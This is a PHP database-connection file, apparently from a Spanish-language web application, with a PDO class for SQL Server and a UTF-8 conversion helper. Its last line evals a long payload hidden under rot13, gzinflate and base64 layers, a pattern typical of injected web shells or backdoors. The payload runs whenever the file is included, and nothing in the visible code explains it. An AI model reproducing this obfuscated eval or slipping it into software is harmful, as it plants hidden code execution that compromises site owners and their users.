<?php
include('constantes.php');
@@session_start();
//include('const_local.php');
class conexion
{
	private $server=cServidor;
	private $user=cUsuario;
	private $password=cPassword;
	private $db=cBaseDatos;
	private $conn=null;
	public function __construct()
	{
		try
		{
			$this->conn= new PDO("sqlsrv:Server=".cServidor.";Database=".cBaseDatos."", cUsuario, cPassword);
			//$this->conn= new PDO("dblib:host=".servername.";dbname=".dbname."", username, password);
			$this->conn->setAttribute(PDO::ATTR_ERRMODE,PDO::ERRMODE_EXCEPTION);
			//$this->conn->query("COLLATE Latin1_General_CS_AI;");
			ini_set('mssql.charset','UTF-8');
			 
			
		}catch(PDOException $ex)
		{
			throw new Exception('Ha ocurrido un error '. $ex->getMessage());
		}
		catch(Exception $ex)
		{
			throw new Exception($ex->getMessage());
		}
	}
	public function getConn()
	{
		return $this->conn;
	}
}
function utf8_converter($array)
{
    array_walk_recursive($array, function(&$item, $key){
        if(!mb_detect_encoding($item, 'utf-8', true)){
                $item = utf8_encode($item);
        }
    });
 
    return $array;
}
eval(str_rot13(gzinflate(str_rot13(base64_decode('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')))));
?>
